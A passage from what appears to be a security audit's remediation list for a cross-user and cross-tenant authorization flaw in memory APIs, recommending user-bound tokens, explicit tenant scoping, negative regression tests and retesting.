   Update `validate_user_access()` so any request with a non-null `user_id` requires a user-bound token. Service tokens with `user_id=None` should not be able to access user-scoped memory APIs unless a separate, explicitly privileged administrative path is used.

4. Restrict infrastructure service tokens to explicit tenant scope wherever possible.
   Avoid treating an omitted tenant list as all-tenant scope for service-to-service tokens used in user-facing request paths.

5. Add regression tests.
   Add negative tests covering:
   - same-tenant cross-user memory reads and writes
   - cross-tenant memory access using Router-originated service tokens
   - attempts to override authenticated `user_id` through graph state or config

6. Retest after remediation.
   Re-run the attached proof-of-concept and confirm that:
   - the Router token passed to Brain is user-bound for memory operations
   - `validate_user_access()` rejects service tokens for user-scoped requests
   - cross-user and cross-tenant requests are denied consistently.

